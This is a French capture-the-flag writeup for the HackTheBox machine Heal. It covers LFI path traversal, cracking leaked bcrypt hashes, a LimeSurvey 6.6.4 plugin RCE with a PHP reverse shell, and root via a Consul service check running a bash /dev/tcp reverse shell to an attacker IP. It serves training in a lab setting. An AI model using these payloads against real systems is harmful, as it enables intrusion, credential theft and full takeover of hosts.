---
description: >-
  Heal HackTheBox Medium Linux machine writeup covering LFI (local file inclusion), RCE (remote code execution) in LimeSurvey, Hash Cracking with Hashcat, and User Pivoting, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Heal HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/640" %}

{% hint style="warning" %}
**Skills:**

* LFI (Local File Inclusion)
* RCE (Remote Code Execution) in LimeSurvey
* Hash Cracking with Hashcat
* User Pivoting
* Privilege Escalation via Consul
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (544).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (545).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.11.46 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (546).png" alt=""><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap: (22,80)

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.11.46 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (547).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/{0FF45857-4D47-4BA8-A332-DBDCC2FDC645}.png" alt="" width="563"><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/{2F7D737A-6C23-41C6-A261-A4FBB8987C21}.png" alt=""><figcaption></figcaption></figure>

Sur le site principal, on trouve la possibilité de **créer un compte utilisateur**.

<figure><img src="../../../.gitbook/assets/image (548).png" alt=""><figcaption></figcaption></figure>

Une fois connecté, on découvre une fonctionnalité permettant **d’exporter un CV au format PDF**.

<figure><img src="../../../.gitbook/assets/image (555).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (556).png" alt=""><figcaption></figcaption></figure>

## Vulnerability LFI (Local File Inclusion)

#### Exploitation LFI via `resume`

En interceptant la requête liée au téléchargement de CV, on découvre une vulnérabilité LFI:

```json
GET /download?filename=../../../../../etc/passwd HTTP/1.1
Host: heal.htb
Authorization: Bearer <token>
```

> ⚠️ Il est **obligatoire d’inclure le token d’authentification**, sinon la requête échoue.

<figure><img src="../../../.gitbook/assets/{BB2FC273-46B8-4371-83FD-0ED35536EBE8}.png" alt=""><figcaption></figcaption></figure>

### Extraction de fichiers sensibles

#### Accès à la base de données SQLite

En énumérant les fichiers sensibles, on découvre une redirection vers `/storage/development.sqlite3`

<figure><img src="../../../.gitbook/assets/image (557).png" alt=""><figcaption></figcaption></figure>

On télécharge la base de données et on extrait deux comptes avec leurs **hashs bcrypt** :

```
admin@heal.htb
$2a$12$bLOjNMD13FW7vBJfHEZ5tu.inAHM/kxF.yTmbLkC8qg4iV5vHqDDO

ralph@heal.htb
$2a$12$dUZ/O7KJT3.zE4TOK8p4RuxH3t.Bz45DSr7A94VLvY9SWx1GCSZnG
```

<figure><img src="../../../.gitbook/assets/image (558).png" alt=""><figcaption></figcaption></figure>

### Crack des hashs

#### Utilisation de Hashcat

On utilise **Hashcat** pour tenter de cracker les hashs via `rockyou.txt` :

```bash
hashcat -m 3200 hash /usr/share/wordlists/rockyou.txt
```

> Résultat : on trouve le mot de passe de **ralph**\
> `ralph@heal.htb : 147258369`

<figure><img src="../../../.gitbook/assets/image (559).png" alt=""><figcaption></figcaption></figure>

### Découverte de sous-domaine : `take-survey`

<figure><img src="../../../.gitbook/assets/image (554).png" alt=""><figcaption></figcaption></figure>

#### Ajout dans `/etc/hosts`

Un nouveau sous-domaine apparaît dans l’application. On l’ajoute à notre fichier hosts

## Vulnerability LimeSurvey CMS

{% embed url="https://nasirli.medium.com/limesurvey-6-6-4-rce-0a54c2c09c5e" %}

<figure><img src="../../../.gitbook/assets/{C71FDCBF-5AD2-48E4-84D2-95FB8C960697}.png" alt=""><figcaption></figcaption></figure>

#### Accès à l’espace admin

On découvre que l’interface d’administration est accessible à l’URL suivante:

`http://take-survey.heal.htb/index.php/admin`

On se connecte avec les identifiants de Ralph :

* **Username** : `ralph`
* **Password** : `147258369`

<figure><img src="../../../.gitbook/assets/image (560).png" alt=""><figcaption></figcaption></figure>

Nous avons repéré que la version utilisée de LimeSurvey était **6.6.4**, qui est vulnérable à une **Remote Code Execution (RCE)**.

<figure><img src="../../../.gitbook/assets/image (2957).png" alt="" width="563"><figcaption></figcaption></figure>

### Exploitation RCE via un Plugin Malveillant

{% embed url="https://github.com/N4s1rl1/Limesurvey-6.6.4-RCE" %}

Nous avons adapté le script d’exploitation à notre situation.

<figure><img src="../../../.gitbook/assets/image (2958).png" alt=""><figcaption></figcaption></figure>

Tout d'abord, nous avons créé un fichier compressé contenant un fichier `config.xml` et un script PHP de reverse shell :

```bash
zip -r N4s1rl1.zip config.xml revshell.php
```

<figure><img src="../../../.gitbook/assets/image (2959).png" alt=""><figcaption></figcaption></figure>

Ensuite, nous avons installé ce plugin malveillant via l'interface web de LimeSurvey.

<figure><img src="../../../.gitbook/assets/image (2960).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2961).png" alt="" width="501"><figcaption></figcaption></figure>

En passant la souris sur le plugin installé, nous avons détecté l'ID du plugin.

<figure><img src="../../../.gitbook/assets/image (2962).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2963).png" alt="" width="563"><figcaption></figcaption></figure>

Après avoir modifié le script pour inclure cet ID, nous avons mis notre écoute sur le port 443 :

```bash
nc -nlvp 443
```

Enfin, nous avons exécuté l'exploit via Python :

```bash
python3 exploit.py http://take-survey.heal.htb ralph 147258369 80
```

<figure><img src="../../../.gitbook/assets/image (2964).png" alt=""><figcaption></figcaption></figure>

#### Traitement de la terminal Linux:

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Pivoting User ron

En explorant la machine, nous avons trouvé un autre utilisateur **ron**.

<figure><img src="../../../.gitbook/assets/{2F7E298B-6E90-4994-9452-18D007F91EAE}.png" alt="" width="563"><figcaption></figcaption></figure>

Un fichier de configuration dans le dossier `application` contenait des identifiants et mots de passe pour l'accès à la base de données :

* username = `db_user`
* password = `AdmiDi0_pA$$w0rd`

<figure><img src="../../../.gitbook/assets/image (2967).png" alt=""><figcaption></figcaption></figure>

Avec ces identifiants, nous avons pu accéder au compte de **ron**, ce qui nous a permis d’obtenir le **flag user.txt**.

<figure><img src="../../../.gitbook/assets/{4EC0BEF1-07E3-46DD-B5FF-1BA92594D0E5}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2972).png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

### Découverte du Port 8500 (Consul)

En observant les ports ouverts, nous avons repéré le port **8500**, qui correspond à l'interface web de Consul.

<figure><img src="../../../.gitbook/assets/image (2973).png" alt=""><figcaption></figcaption></figure>

Après avoir effectué une requête sur `127.0.0.1:8500/ui/`, nous avons trouvé la version de Consul **1.19.2**.

```bash
curl 127.0.0.1:8500/ui/
```

<figure><img src="../../../.gitbook/assets/image (2974).png" alt=""><figcaption></figcaption></figure>

#### Vérification de l'Accès à l'API REST

Nous avons testé l'API REST de Consul pour vérifier si elle était accessible sans authentification :

```bash
curl http://127.0.0.1:8500/v1/agent/self
```

Nous avons obtenu une réponse confirmant que l'API était ouverte.

### Exploitation via une Check Malveillante

Nous avons enregistré un service avec une check malveillante en utilisant une commande bash pour ouvrir un reverse shell vers notre machine :

```bash
nc -lvnp 4444
```

#### Enregistrement d’un service avec une check malveillante

Consul permet d’enregistrer dynamiquement des services via une requête HTTP. On exploite cela pour créer une "check" qui exécute une commande bash.

```bash
curl -X PUT http://127.0.0.1:8500/v1/agent/service/register -d '{
  "Name": "pwned",
  "ID": "pwned",
  "Check": {
    "Args": ["/bin/bash", "-c", "bash -i >& /dev/tcp/10.10.14.192/4444 0>&1"],
    "Interval": "10s"
  }
}'
```

Ce que fait ce payload :

* `Check.Args[]` : contient une commande bash qui ouvre un **reverse shell**.
* `Interval`: définit une exécution automatique toutes les 10 secondes.

En exécutant ce payload, nous avons réussi à obtenir un shell root.

<figure><img src="../../../.gitbook/assets/{ECA0A6E5-FC3C-4FE7-BFB8-AF9E5F0EEC6F}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2975).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{6A608BB4-A096-46A6-96C7-822A3D8F79F7}.png" alt="" width="344"><figcaption></figcaption></figure>
